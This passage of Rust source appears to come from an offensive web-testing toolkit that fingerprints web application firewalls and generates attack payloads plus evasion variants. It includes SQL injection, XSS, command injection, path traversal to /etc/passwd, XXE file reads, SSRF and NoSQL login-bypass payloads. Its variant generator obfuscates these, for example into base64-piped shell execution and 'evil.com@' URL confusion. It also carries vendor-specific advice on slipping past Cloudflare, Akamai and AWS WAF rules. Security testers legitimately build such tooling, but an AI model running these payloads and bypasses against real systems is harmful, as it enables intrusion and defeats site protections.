        let mut class_counts: std::collections::BTreeMap<String, i64> =
            std::collections::BTreeMap::new();
        for p in PAYLOAD_LIBRARY.iter() {
            let pc = p
                .get("vuln_class")
                .and_then(|v| v.as_str())
                .unwrap_or("")
                .to_ascii_lowercase();
            *class_counts.entry(pc.clone()).or_insert(0) += 1;
            if !vuln_class.is_empty() && pc != vuln_class {
                continue;
            }
            if !keyword.is_empty() {
                let hay = format!(
                    "{} {} {} {} {}",
                    p.get("title").and_then(|v| v.as_str()).unwrap_or(""),
                    p.get("payload").and_then(|v| v.as_str()).unwrap_or(""),
                    p.get("notes").and_then(|v| v.as_str()).unwrap_or(""),
                    p.get("tags")
                        .and_then(|v| v.as_array())
                        .map(|a| a
                            .iter()
                            .filter_map(|x| x.as_str())
                            .collect::<Vec<_>>()
                            .join(" "))
                        .unwrap_or_default(),
                    pc
                )
                .to_ascii_lowercase();
                if !hay.contains(&keyword) {
                    continue;
                }
            }
            total += 1;
            if results.len() < limit {
                results.push(p.clone());
            }
        }
        Ok(json!({
            "vuln_class": vuln_class,
            "keyword": keyword,
            "total": total,
            "results": results,
            "classes": class_counts
        })
        .to_string())
    }

    pub(super) async fn dispatch_web(&self, tool: &str, args: &Value) -> Result<String, String> {
        match tool {
            "jwt_parse" => self.tool_jwt_parse(args),
            "jwt_forge" => self.tool_jwt_forge(args),
            "jwt_crack" => self.tool_jwt_crack(args),
            "graphql_plan" => self.tool_graphql_plan(args),
            "oauth_audit" => self.tool_oauth_audit(args),
            "cookie_audit" => self.tool_cookie_audit(args),
            "waf_detect" => self.tool_waf_detect(args).await,
            "waf_bypass_payload" => self.tool_waf_bypass_payload(args),
            "payload_library_search" => self.tool_payload_library_search(args),
            other => Err(format!("unknown tool: {other}")),
        }
    }
}

// ==================== 辅助实现 ====================

fn value_to_header(v: &Value) -> String {
    match v {
        Value::String(s) => s.clone(),
        Value::Array(a) => a
            .iter()
            .map(|x| x.as_str().unwrap_or("").to_string())
            .collect::<Vec<_>>()
            .join(", "),
        other => other.to_string(),
    }
}

fn percent_decode(s: &str) -> String {
    let bytes = s.as_bytes();
    let mut out: Vec<u8> = Vec::with_capacity(bytes.len());
    let mut i = 0;
    while i < bytes.len() {
        match bytes[i] {
            b'+' => {
                out.push(b' ');
                i += 1;
            }
            b'%' if i + 2 < bytes.len() => {
                let hex = &s[i + 1..i + 3];
                if let Ok(v) = u8::from_str_radix(hex, 16) {
                    out.push(v);
                    i += 3;
                } else {
                    out.push(bytes[i]);
                    i += 1;
                }
            }
            b => {
                out.push(b);
                i += 1;
            }
        }
    }
    String::from_utf8_lossy(&out).to_string()
}

fn parse_url_params(url: &str) -> std::collections::BTreeMap<String, Vec<String>> {
    let mut map: std::collections::BTreeMap<String, Vec<String>> =
        std::collections::BTreeMap::new();
    let mut parse_part = |part: &str| {
        for pair in part.split('&') {
            if pair.is_empty() {
                continue;
            }
            let (k, v) = match pair.split_once('=') {
                Some((k, v)) => (k, v),
                None => (pair, ""),
            };
            map.entry(percent_decode(k))
                .or_default()
                .push(percent_decode(v));
        }
    };
    let (before_frag, frag) = match url.split_once('#') {
        Some((a, b)) => (a, b),
        None => (url, ""),
    };
    if let Some((_, q)) = before_frag.split_once('?') {
        parse_part(q);
    }
    if !frag.is_empty() && frag.contains('=') {
        parse_part(frag);
    }
    map
}

fn unwrap_gql_type(t: Option<&Value>) -> (String, bool, bool) {
    let Some(t) = t else {
        return ("Unknown".into(), false, false);
    };
    let mut node = t;
    let mut non_null = false;
    let mut is_list = false;
    if node.get("kind").and_then(|v| v.as_str()) == Some("NON_NULL") {
        non_null = true;
        if let Some(inner) = node.get("ofType") {
            node = inner;
        }
    }
    if node.get("kind").and_then(|v| v.as_str()) == Some("LIST") {
        is_list = true;
        if let Some(inner) = node.get("ofType") {
            node = inner;
        }
        if node.get("kind").and_then(|v| v.as_str()) == Some("NON_NULL") {
            if let Some(inner) = node.get("ofType") {
                node = inner;
            }
        }
    }
    let name = node
        .get("name")
        .and_then(|v| v.as_str())
        .unwrap_or("Unknown")
        .to_string();
    (name, is_list, non_null)
}

fn gql_placeholder(
    type_name: &str,
    is_list: bool,
    non_null: bool,
    types: &std::collections::HashMap<String, Value>,
    depth: i32,
) -> String {
    if is_list {
        let item = gql_placeholder(type_name, false, false, types, depth - 1);
        return format!("[{item}]");
    }
    match type_name.to_ascii_lowercase().as_str() {
        "int" | "float" => return "1".into(),
        "boolean" => return "true".into(),
        "id" => return "\"1\"".into(),
        "string" => return "\"test\"".into(),
        _ => {}
    }
    let Some(meta) = types.get(type_name) else {
        return if non_null {
            "\"test\"".into()
        } else {
            "null".into()
        };
    };
    match meta.get("kind").and_then(|v| v.as_str()).unwrap_or("") {
        "ENUM" => meta
            .get("enumValues")
            .and_then(|v| v.as_array())
            .and_then(|a| a.first())
            .and_then(|v| v.get("name"))
            .and_then(|v| v.as_str())
            .map(|s| s.to_string())
            .unwrap_or_else(|| "null".into()),
        "INPUT_OBJECT" => {
            if depth <= 0 {
                return if non_null { "{}".into() } else { "null".into() };
            }
            let mut req_fields = Vec::new();
            if let Some(fields) = meta.get("inputFields").and_then(|v| v.as_array()) {
                for f in fields {
                    let (ft, fl, fnl) = unwrap_gql_type(f.get("type"));
                    if !fnl {
                        continue;
                    }
                    let name = f.get("name").and_then(|v| v.as_str()).unwrap_or("");
                    let child = gql_placeholder(&ft, fl, fnl, types, depth - 1);
                    req_fields.push(format!("{name}: {child}"));
                }
            }
            if req_fields.is_empty() {
                if non_null { "{}".into() } else { "null".into() }
            } else {
                format!("{{ {} }}", req_fields.join(", "))
            }
        }
        "SCALAR" => "\"test\"".into(),
        _ => {
            if non_null {
                "\"test\"".into()
            } else {
                "null".into()
            }
        }
    }
}

fn gql_selection(
    type_name: &str,
    types: &std::collections::HashMap<String, Value>,
    depth: i32,
) -> String {
    if depth <= 0 {
        return String::new();
    }
    let Some(t) = types.get(type_name) else {
        return String::new();
    };
    let kind = t.get("kind").and_then(|v| v.as_str()).unwrap_or("");
    if kind != "OBJECT" && kind != "INTERFACE" {
        return String::new();
    }
    let builtin = ["String", "Int", "Float", "Boolean", "ID"];
    let mut picks: Vec<String> = Vec::new();
    if let Some(fields) = t.get("fields").and_then(|v| v.as_array()) {
        for f in fields.iter().take(8) {
            let (ret, is_list, _) = unwrap_gql_type(f.get("type"));
            if is_list {
                continue;
            }
            let is_scalar = builtin.contains(&ret.as_str())
                || types
                    .get(&ret)
                    .and_then(|x| x.get("kind"))
                    .and_then(|v| v.as_str())
                    .map(|k| k == "SCALAR" || k == "ENUM")
                    .unwrap_or(false);
            if is_scalar {
                if let Some(n) = f.get("name").and_then(|v| v.as_str()) {
                    picks.push(n.to_string());
                }
            }
            if picks.len() >= 3 {
                break;
            }
        }
    }
    if picks.is_empty() {
        String::new()
    } else {
        format!("{{ {} }}", picks.join(" "))
    }
}

fn generate_gql_query(
    field_name: &str,
    kind: &str,
    types: &std::collections::HashMap<String, Value>,
    query_fields: &[Value],
    mutation_fields: &[Value],
) -> String {
    let list = if kind == "query" {
        query_fields
    } else {
        mutation_fields
    };
    let Some(fld) = list
        .iter()
        .find(|f| f.get("name").and_then(|v| v.as_str()) == Some(field_name))
    else {
        return String::new();
    };
    let mut arg_strs = Vec::new();
    if let Some(args) = fld.get("args").and_then(|v| v.as_array()) {
        for a in args {
            let name = a.get("name").and_then(|v| v.as_str()).unwrap_or("");
            let tname = a.get("type").and_then(|v| v.as_str()).unwrap_or("String");
            let is_list = a.get("is_list").and_then(|v| v.as_bool()).unwrap_or(false);
            let non_null = a.get("non_null").and_then(|v| v.as_bool()).unwrap_or(false);
            let ph = gql_placeholder(tname, is_list, non_null, types, 4);
            arg_strs.push(format!("{name}: {ph}"));
        }
    }
    let ret = fld
        .get("return_type")
        .and_then(|v| v.as_str())
        .unwrap_or("");
    let selection = gql_selection(ret, types, 2);
    let mut head = format!("{kind} {{ {field_name}");
    if !arg_strs.is_empty() {
        head.push('(');
        head.push_str(&arg_strs.join(", "));
        head.push(')');
    }
    if !selection.is_empty() {
        head.push(' ');
        head.push_str(&selection);
    }
    head.push_str(" }");
    head
}

fn cookie_framework(name: &str) -> Option<String> {
    let fw = match name.to_ascii_lowercase().as_str() {
        "sessionid" | "csrftoken" => "Django",
        "session" => "Flask",
        "_session_id" | "_rails_session" => "Rails",
        "rack.session" => "Rack",
        "connect.sid" => "Express (connect)",
        "express.sid" => "Express",
        "laravel_session" => "Laravel",
        "xsrf-token" => "Angular",
        "asp.net_sessionid" => "ASP.NET",
        ".aspxauth" => "ASP.NET Forms",
        "phpsessid" => "PHP",
        "jsessionid" => "Java Servlet",
        "ci_session" => "CodeIgniter",
        "symfony" => "Symfony",
        "yii_csrf_token" => "Yii2",
        "dmg_session" => "Spring Security",
        "remember_token" => "Devise / custom",
        _ => return None,
    };
    Some(fw.to_string())
}

fn classify_cookie_chars(value: &str) -> Value {
    let mut lower = 0i64;
    let mut upper = 0i64;
    let mut digit = 0i64;
    let mut b64 = 0i64;
    let mut hexc = 0i64;
    let mut other = 0i64;
    for ch in value.chars() {
        if ch.is_ascii_hexdigit() {
            hexc += 1;
        }
        if ch.is_ascii_lowercase() {
            lower += 1;
        } else if ch.is_ascii_uppercase() {
            upper += 1;
        } else if ch.is_ascii_digit() {
            digit += 1;
        } else if "+/=-_".contains(ch) {
            b64 += 1;
        } else {
            other += 1;
        }
    }
    json!({
        "lower": lower,
        "upper": upper,
        "digit": digit,
        "base64": b64,
        "hex": hexc,
        "other": other
    })
}

fn is_b64_like(value: &str) -> bool {
    !value.is_empty()
        && value
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || "+/=-_".contains(c))
}

fn try_cookie_jwt(value: &str) -> Option<Value> {
    let parts: Vec<&str> = value.split('.').collect();
    if parts.len() != 3 {
        return None;
    }
    let header = jwt_decode_segment(parts[0])?;
    let body = jwt_decode_segment(parts[1])?;
    Some(json!({ "header": header, "body": body }))
}

fn try_cookie_b64_json(value: &str) -> Option<Value> {
    if !is_b64_like(value) {
        return None;
    }
    let raw = b64url_decode(value)?;
    let text = String::from_utf8_lossy(&raw);
    serde_json::from_str::<Value>(&text).ok()
}

// ==================== WAF 指纹与绕过实现 ====================

struct WafAnalysis {
    vendors: Vec<(String, i64, Vec<String>)>,
    blocked: bool,
}

fn analyze_waf_fingerprint(
    status: i64,
    headers: &std::collections::BTreeMap<String, String>,
    cookies: &str,
    body: &str,
) -> WafAnalysis {
    let header_get = |k: &str| headers.get(k).map(|s| s.as_str()).unwrap_or("");
    let server = header_get("server").to_ascii_lowercase();
    let body_lower = body.to_ascii_lowercase();
    let cookie_lower = cookies.to_ascii_lowercase();
    let mut vendors: Vec<(String, i64, Vec<String>)> = Vec::new();
    let mut add = |vendor: &str, evidence: Vec<String>| {
        if !evidence.is_empty() {
            let score = evidence.len() as i64;
            vendors.push((vendor.to_string(), score, evidence));
        }
    };

    // Cloudflare
    let mut ev = Vec::new();
    if !header_get("cf-ray").is_empty() {
        ev.push("header: cf-ray".into());
    }
    if !header_get("cf-cache-status").is_empty() {
        ev.push("header: cf-cache-status".into());
    }
    if server.contains("cloudflare") {
        ev.push("server: cloudflare".into());
    }
    if cookie_lower.contains("__cfduid") || cookie_lower.contains("cf_clearance") {
        ev.push("cookie: __cfduid/cf_clearance".into());
    }
    if body_lower.contains("attention required! | cloudflare")
        || body_lower.contains("just a moment...")
        || body_lower.contains("cf-chl")
    {
        ev.push("body: cloudflare challenge".into());
    }
    add("Cloudflare", ev);

    // AWS WAF
    let mut ev = Vec::new();
    if !header_get("x-amzn-requestid").is_empty() {
        ev.push("header: x-amzn-requestid".into());
    }
    if !header_get("x-amz-cf-id").is_empty() {
        ev.push("header: x-amz-cf-id (CloudFront)".into());
    }
    if body_lower.contains("request blocked") || body_lower.contains("aws waf") {
        ev.push("body: request blocked / aws waf".into());
    }
    add("AWS WAF", ev);

    // Akamai
    let mut ev = Vec::new();
    if server.contains("akamaighost") || server.contains("akamai") {
        ev.push("server: AkamaiGHost".into());
    }
    if !header_get("x-akamai-transformed").is_empty()
        || !header_get("x-akamai-request-id").is_empty()
    {
        ev.push("header: x-akamai-*".into());
    }
    if cookie_lower.contains("_abck")
        || cookie_lower.contains("bm_sz")
        || cookie_lower.contains("ak_bmsc")
    {
        ev.push("cookie: _abck/bm_sz/ak_bmsc".into());
    }
    if body_lower.contains("access denied") && body_lower.contains("reference #") {
        ev.push("body: access denied + reference #".into());
    }
    add("Akamai", ev);

    // Imperva / Incapsula
    let mut ev = Vec::new();
    if header_get("x-cdn").to_ascii_lowercase().contains("imperva")
        || !header_get("x-iinfo").is_empty()
    {
        ev.push("header: x-cdn: Imperva / x-iinfo".into());
    }
    if cookie_lower.contains("incap_ses_") || cookie_lower.contains("visid_incap_") {
        ev.push("cookie: incap_ses_/visid_incap_".into());
    }
    if body_lower.contains("incapsula incident") || body_lower.contains("imperva") {
        ev.push("body: Incapsula/Imperva".into());
    }
    add("Imperva/Incapsula", ev);

    // Sucuri
    let mut ev = Vec::new();
    if !header_get("x-sucuri-id").is_empty() || !header_get("x-sucuri-cache").is_empty() {
        ev.push("header: x-sucuri-id / x-sucuri-cache".into());
    }
    if server.contains("sucuri") {
        ev.push("server: Sucuri".into());
    }
    if body_lower.contains("sucuri website firewall") {
        ev.push("body: Sucuri firewall".into());
    }
    add("Sucuri", ev);

    // F5 BIG-IP
    let mut ev = Vec::new();
    if cookie_lower.contains("bigipserver") || cookie_lower.contains("ts01") {
        ev.push("cookie: BIGipServer/TS01".into());
    }
    if body_lower.contains("the requested url was rejected") {
        ev.push("body: BIG-IP rejected".into());
    }
    add("F5 BIG-IP", ev);

    // ModSecurity / OWASP CRS
    let mut ev = Vec::new();
    if body_lower.contains("modsecurity") || body_lower.contains("mod_security") {
        ev.push("body: ModSecurity".into());
    }
    if status == 406 && body_lower.contains("not acceptable") {
        ev.push("status 406 + Not Acceptable".into());
    }
    add("ModSecurity/OWASP CRS", ev);

    // 国产与其它
    let mut ev = Vec::new();
    if cookie_lower.contains("safedog")
        || body_lower.contains("安全狗")
        || body_lower.contains("safedog")
    {
        ev.push("cookie/body: 安全狗".into());
    }
    add("安全狗", ev);

    let mut ev = Vec::new();
    if cookie_lower.contains("yunsuo_session_verify") || body_lower.contains("yunsuo") {
        ev.push("cookie/body: 知道创宇".into());
    }
    add("知道创宇", ev);

    let mut ev = Vec::new();
    if cookie_lower.contains("acw_tc")
        || cookie_lower.contains("aliyungf_tc")
        || !header_get("x-ali-cdn").is_empty()
        || body_lower.contains("aliyun")
    {
        ev.push("cookie/header/body: 阿里云 WAF".into());
    }
    add("阿里云 WAF", ev);

    let mut ev = Vec::new();
    if body_lower.contains("tencent cloud waf") || body_lower.contains("腾讯云 waf") {
        ev.push("body: 腾讯云 WAF".into());
    }
    add("腾讯云 WAF", ev);

    let mut ev = Vec::new();
    if cookie_lower.contains("360wzws") || body_lower.contains("360wzws") {
        ev.push("cookie/body: 360 WAF".into());
    }
    add("360 WAF", ev);

    let mut ev = Vec::new();
    if cookie_lower.contains("fortiwafsid") || body_lower.contains("fortiweb") {
        ev.push("cookie/body: FortiWeb".into());
    }
    add("FortiWeb", ev);

    let mut ev = Vec::new();
    if cookie_lower.contains("barra_counter_session") || body_lower.contains("barracuda") {
        ev.push("cookie/body: Barracuda".into());
    }
    add("Barracuda", ev);

    // CDN 线索（仅记录，不等同 WAF）
    let mut ev = Vec::new();
    if header_get("via")
        .to_ascii_lowercase()
        .contains("cloudfront")
    {
        ev.push("via: cloudfront".into());
    }
    add("CloudFront(CDN)", ev);
    let mut ev = Vec::new();
    if !header_get("x-fastly-request-id").is_empty()
        || header_get("via").to_ascii_lowercase().contains("fastly")
    {
        ev.push("header: Fastly".into());
    }
    add("Fastly(CDN)", ev);

    let block_markers = [
        "blocked",
        "access denied",
        "attention required",
        "just a moment",
        "request rejected",
        "web application firewall",
        "拦截",
        "访问被拒绝",
        "安全验证",
        "captcha",
        "challenge required",
    ];
    let blocked_status = matches!(status, 403 | 406 | 429 | 503);
    let blocked_body = block_markers.iter().any(|m| body_lower.contains(m));
    let blocked = (blocked_status && blocked_body) || blocked_body;
    vendors.sort_by(|a, b| b.1.cmp(&a.1));
    WafAnalysis { vendors, blocked }
}

fn waf_recommendations(vendor: &str) -> Vec<&'static str> {
    match vendor {
        "Cloudflare" => vec![
            "Managed Rules 为签名+ML：先做 payload 混淆（编码/注释/替代语法）",
            "Bot Fight 会做 JA3 指纹：使用 curl-impersonate 或 httpx[http2] 模拟浏览器",
            "检查 /cdn-cgi/trace 确认；寻找未接入 Cloudflare 的子域",
            "Workers/Pages 默认规则弱于主反代；注意源站可能信任 X-Forwarded-For",
        ],
        "AWS WAF" => vec![
            "规则组有固定检查预算（约 8KB body），超过上限的尾部默认不检查（验证一次即停）",
            "检查非 WAF 区域端点或影子 API 网关是否缺少规则",
        ],
        "Akamai" => vec![
            "期望 ABCK/bm_sz 等 sensor cookie，缺失 403；需真实浏览器或模拟传感器",
            "寻找未激活 Property 的子域（常无 WAF）",
            "测试环境可尝试 Pragma: akamai-x-cache-on 等调试头",
        ],
        "ModSecurity/OWASP CRS" => vec![
            "CRS 规则公开：读取触发规则（规则 ID/响应）针对性构造",
            "PL1 可被混淆/替代语法绕过；尝试 Content-Type/charset 混淆",
            "JSON body 检查依赖 JSON 解析器是否启用，很多部署未启用",
            "确认是否处于 DetectionOnly",
        ],
        "Imperva/Incapsula" => vec![
            "需要 incap_ses_* cookie；无 cookie 的机器人会 403",
            "Reputation 评分对高噪声扫描敏感：降速并优先源站 IP 发现",
        ],
        "Sucuri" => vec!["签名重但编码/注释混淆通常可绕过大部分规则；用 X-Sucuri-Cache 确认"],
        "F5 BIG-IP" => vec!["检查 BIGipServer cookie 与 ASM 规则；尝试编码/分块绕过"],
        "CloudFront(CDN)" => vec!["CloudFront 仅 CDN 不等于 WAF；检查是否挂 WAF 规则与源站暴露"],
        "Fastly(CDN)" => vec!["Fastly 仅 CDN 不等于 WAF；检查 VCL 规则与源站暴露"],
        _ => vec!["记录指纹证据并继续 payload 混淆 / HTTP 层绕过 / 源站发现"],
    }
}

fn baseline_payload(vuln_class: &str) -> &'static str {
    match vuln_class {
        "sqli" | "sql" | "sql-injection" => "' OR '1'='1' -- ",
        "xss" => "<script>alert(1)</script>",
        "command" | "cmdi" | "command-injection" | "rce" => "; id",
        "traversal" | "lfi" | "path-traversal" => "../../../../etc/passwd",
        "ssrf" => "http://127.0.0.1/",
        "xxe" => "<!DOCTYPE r [<!ENTITY x SYSTEM \"file:///etc/passwd\">]><r>&x;</r>",
        "ssti" => "{{7*7}}",
        "ldap" | "ldapi" => "*)(uid=*))(|(uid=*",
        "nosqli" | "nosql" => "{\"username\":{\"$ne\":null},\"password\":{\"$ne\":null}}",
        _ => "",
    }
}

fn percent_encode_all(s: &str, safe: &str) -> String {
    let mut out = String::new();
    for b in s.as_bytes() {
        let c = *b as char;
        if c.is_ascii_alphanumeric() || safe.contains(c) {
            out.push(c);
        } else {
            out.push_str(&format!("%{:02X}", b));
        }
    }
    out
}

fn mixed_case_keywords(s: &str, keywords: &[&str]) -> String {
    let mut out = s.to_string();
    for kw in keywords {
        let re = Regex::new(&format!("(?i){}", regex::escape(kw))).ok();
        if let Some(re) = re {
            out = re
                .replace_all(&out, |caps: &regex::Captures| {
                    let m = caps.get(0).map(|m| m.as_str()).unwrap_or("");
                    m.chars()
                        .enumerate()
                        .map(|(i, c)| {
                            if i % 2 == 0 {
                                c.to_ascii_uppercase()
                            } else {
                                c.to_ascii_lowercase()
                            }
                        })
                        .collect::<String>()
                })
                .to_string();
        }
    }
    out
}

fn replace_ci(s: &str, from: &str, to: &str) -> String {
    match Regex::new(&format!("(?i){}", regex::escape(from))) {
        Ok(re) => re.replace_all(s, to).to_string(),
        Err(_) => s.to_string(),
    }
}

fn generate_bypass_variants(payload: &str, vuln_class: &str, level: &str) -> Vec<Value> {
    let mut out: Vec<Value> = Vec::new();
    let mut push = |technique: &str, variant: String, note: &str| {
        if variant != payload
            && !out
                .iter()
                .any(|v| v.get("payload").and_then(|x| x.as_str()) == Some(variant.as_str()))
        {
            out.push(json!({
                "technique": technique,
                "payload": variant,
                "note": note
            }));
        }
    };

    // 通用编码层
    push(
        "url-encode",
        percent_encode_all(payload, "-_.~"),
        "URL 编码全部特殊字符",
    );
    push(
        "double-url-encode",
        percent_encode_all(&percent_encode_all(payload, "-_.~"), "-_.~"),
        "双重 URL 编码（绕过只解码一次的检查）",
    );
    push(
        "mixed-case-keywords",
        mixed_case_keywords(
            payload,
            &[
                "union", "select", "from", "where", "and", "or", "script", "alert", "onload",
                "onerror", "sleep", "waitfor", "cat", "etc", "passwd",
            ],
        ),
        "关键字大小写混合",
    );
    push(
        "whitespace-comment",
        payload.replace(' ', "/**/"),
        "空格替换为 /**/ 注释",
    );
    push(
        "whitespace-tab",
        payload.replace(' ', "%09"),
        "空格替换为 %09",
    );
    push(
        "whitespace-newline",
        payload.replace(' ', "%0a"),
        "空格替换为 %0a",
    );
    push(
        "quote-unicode",
        payload.replace('\'', "%u0027"),
        "单引号 Unicode 编码 %u0027",
    );
    push(
        "quote-entity",
        payload.replace('\'', "&#39;"),
        "单引号 HTML 实体 &#39;",
    );
    push(
        "lt-entity",
        payload.replace('<', "&#x3c;").replace('>', "&#x3e;"),
        "尖括号 HTML 实体编码",
    );
    push(
        "lt-unicode-js",
        payload.replace('<', "\\u003c").replace('>', "\\u003e"),
        "尖括号 JS Unicode 转义（JS 上下文）",
    );

    match vuln_class {
        "sqli" | "sql" | "sql-injection" => {
            push(
                "sql-comment-split",
                replace_ci(
                    &replace_ci(payload, "union", "UN/**/ION"),
                    "select",
                    "SEL/**/ECT",
                ),
                "UNION/SELECT 关键字内插入 /**/ 注释",
            );
            push(
                "sql-version-comment",
                replace_ci(
                    &replace_ci(payload, "union", "/*!50000UNION*/"),
                    "select",
                    "/*!50000SELECT*/",
                ),
                "MySQL 版本注释包裹关键字",
            );
            push(
                "sql-or-to-concat",
                replace_ci(&replace_ci(payload, " or ", " || "), " and ", " && "),
                "OR→||、AND→&& 替代语法",
            );
            push(
                "sql-space-a0",
                payload.replace(' ', "%a0"),
                "空格替换为 %a0",
            );
            push(
                "sql-comment-eol",
                format!("{}#", payload.trim_end()),
                "-- 注释替换为 #（MySQL）",
            );
        }
        "xss" => {
            push(
                "xss-eval-name",
                replace_ci(
                    &replace_ci(payload, "alert(1)", "eval(name)"),
                    "alert(1)",
                    "eval(name)",
                ),
                "用无括号 eval(name) 替代 alert(1)",
            );
            push(
                "xss-svg-onload",
                payload
                    .replace("<script>", "<svg/onload=")
                    .replace("</script>", ">"),
                "<script> 替换为 <svg/onload=...>",
            );
            push(
                "xss-script-split",
                payload.replace("<script>", "<scr<script>ipt>"),
                "script 标签嵌套拆分（绕过一次替换）",
            );
            push(
                "xss-event-case",
                payload
                    .replace("onerror", "OnErRoR")
                    .replace("onload", "OnLoAd"),
                "事件名大小写混淆",
            );
        }
        "command" | "cmdi" | "command-injection" | "rce" => {
            push(
                "cmd-ifs",
                payload.replace(' ', "${IFS}"),
                "空格替换为 ${IFS}",
            );
            push(
                "cmd-ifs-digit",
                payload.replace(' ', "$IFS$9"),
                "空格替换为 $IFS$9",
            );
            push("cmd-at", payload.replace(' ', "$@"), "空格替换为 $@");
            push(
                "cmd-newline-sep",
                payload.replace(';', "%0a"),
                "分号替换为 %0a 换行",
            );
            push(
                "cmd-wildcard",
                payload.replace("cat ", "c?t ").replace("passwd", "passw?"),
                "文件名/命令通配符替代（cat → c?t、passwd → passw?）",
            );
            let cmd = payload.trim_start_matches([';', '|', '&', ' ']);
            use base64::Engine as _;
            let b64 = base64::engine::general_purpose::STANDARD.encode(cmd.as_bytes());
            push(
                "cmd-base64-pipe",
                format!("echo {b64}|base64 -d|sh"),
                "base64 管道执行（隐藏明文关键字）",
            );
        }
        "traversal" | "lfi" | "path-traversal" => {
            push(
                "lfi-dotdot-url",
                payload.replace("../", "..%2f"),
                "../ 替换为 ..%2f",
            );
            push(
                "lfi-dotdot-double-url",
                payload.replace("../", "..%252f"),
                "../ 替换为 ..%252f（双重编码）",
            );
            push(
                "lfi-dotdot-nested",
                payload.replace("../", "....//"),
                "../ 替换为 ....//",
            );
            push(
                "lfi-dotdot-semicolon",
                payload.replace("../", "..;/"),
                "../ 替换为 ..;/（路径参数归一化差异）",
            );
            push(
                "lfi-dot-encoded",
                payload.replace("../", "%2e%2e%2f"),
                "../ 替换为 %2e%2e%2f",
            );
            push(
                "lfi-slash-encoded",
                payload.replace('/', "%2f"),
                "斜杠编码为 %2f",
            );
            push(
                "lfi-null-suffix",
                format!("{payload}%00.png"),
                "末尾追加 %00.png（旧版 C 后端截断）",
            );
        }
        "ssrf" => {
            for (tech, host) in [
                ("ssrf-decimal-ip", "2130706433"),
                ("ssrf-hex-ip", "0x7f000001"),
                ("ssrf-octal-ip", "0177.0.0.1"),
                ("ssrf-short-ip", "127.1"),
                ("ssrf-ipv6-loopback", "[::1]"),
                ("ssrf-zero-ip", "0.0.0.0"),
                ("ssrf-nip-io", "127.0.0.1.nip.io"),
            ] {
                push(
                    tech,
                    payload
                        .replace("127.0.0.1", host)
                        .replace("localhost", host),
                    "回环地址替换为等价写法绕过黑名单",
                );
            }
            push(
                "ssrf-userinfo-confusion",
                payload.replacen("http://", "http://evil.com@", 1),
                "插入 userinfo @ 制造 URL 解析差异",
            );
            push(
                "ssrf-scheme-case",
                replace_ci(payload, "http://", "HTTP://"),
                "协议大小写混淆",
            );
        }
        "xxe" => {
            push(
                "xxe-lowercase-doctype",
                replace_ci(payload, "<!DOCTYPE", "<!doctype"),
                "DOCTYPE 大小写混淆",
            );
            push(
                "xxe-php-filter",
                payload.replace(
                    "file:///etc/passwd",
                    "php://filter/convert.base64-encode/resource=index.php",
                ),
                "file:// 替换为 php://filter 读源码（base64 输出）",
            );
            push(
                "xxe-single-quotes",
                payload.replace('"', "'"),
                "双引号替换为单引号",
            );
        }
        "ssti" => {
            for (tech, p) in [
                ("ssti-dollar", "${7*7}"),
                ("ssti-erb", "#{7*7}"),
                ("ssti-asp", "<%= 7*7 %>"),
                ("ssti-twig-str", "{{7*'7'}}"),
                ("ssti-config", "{{config}}"),
            ] {
                push(tech, p.to_string(), "不同模板引擎基线探测");
            }
        }
        "ldap" | "ldapi" => {
            push(
                "ldap-wildcard-suffix",
                format!("{payload}*"),
                "追加通配符匹配任意条目",
            );
            push("ldap-null-byte", format!("{payload}\\00"), "追加空字节截断");
            push(
                "ldap-password-wildcard",
                format!("{payload})(|(password=*)"),
                "追加密码通配过滤",
            );
        }
        "nosqli" | "nosql" => {
            push(
                "nosqli-ne-null",
                "{\"username\":{\"$ne\":null},\"password\":{\"$ne\":null}}".into(),
                "$ne 操作符绕过登录",
            );
            push(
                "nosqli-where-sleep",
                "{\"$where\":\"sleep(5000)\"}".into(),
                "$where JS 执行时间盲注",
            );
            push(
                "nosqli-regex",
                "{\"username\":{\"$regex\":\"^admin\"},\"password\":{\"$ne\":\"\"}}".into(),
                "$regex 盲注枚举",
            );
        }
        _ => {}
    }

    if level == "light" {
        out.truncate(8);
    } else if level == "medium" {
        out.truncate(20);
    }
    out
}

fn http_layer_hints(vuln_class: &str, level: &str) -> Vec<String> {
    let mut hints = vec![
        "Chunked：Transfer-Encoding: chunked 拆分/隐藏请求体（需确认目标解析）".to_string(),
        "Content-Type 混淆：text/plain / application/json / form / multipart 互换".to_string(),
        "charset 技巧：UTF-16LE / UTF-7 / IBM037（WAF 按 UTF-8 检查，应用按声明解码）".to_string(),
        "HPP 参数污染：重复参数（WAF 取首个、应用取最后或拼接）".to_string(),
        "路径归一化：..;/、//、%2e、;/ 让 WAF 与路由匹配到不同路径".to_string(),
        "方法篡改：HEAD/OPTIONS/PUT/TRACE 或 X-HTTP-Method-Override".to_string(),
        "Host/SNI 不一致：--resolve 指向源站 + 内部 Host 头".to_string(),
        "源站发现：证书透明/未接入 CDN 子域/被动 DNS/SSRF 回连".to_string(),
        "速率与指纹：轮换 UA/TLS（curl-impersonate）、抖动退避、遇 429 降速".to_string(),
    ];
    if level == "heavy" {
        hints.push(
            "AWS WAF 检查上限：用约 9KB 填充把 payload 推到检查上限之后（仅验证一次）".into(),
        );
        hints.push("HTTP/2 伪头 :path 混淆 / h2c 升级（与请求走私配合）".into());
        hints.push("Multipart 藏参：payload 放入 WAF 不检查的 part/文件名/重复字段".into());
    }
    if vuln_class == "sqli" {
        hints.push(
            "SQL 替代语法：UNION-less 布尔/时间盲注、|| 拼接、CAST/CONVERT、JSON 路径".into(),
        );
    }
    if vuln_class == "xss" {
        hints.push(
            "XSS 替代：<svg/onload>、<details open ontoggle>、无括号 eval(name)、CSP 绕过".into(),
        );
    }
    hints
}
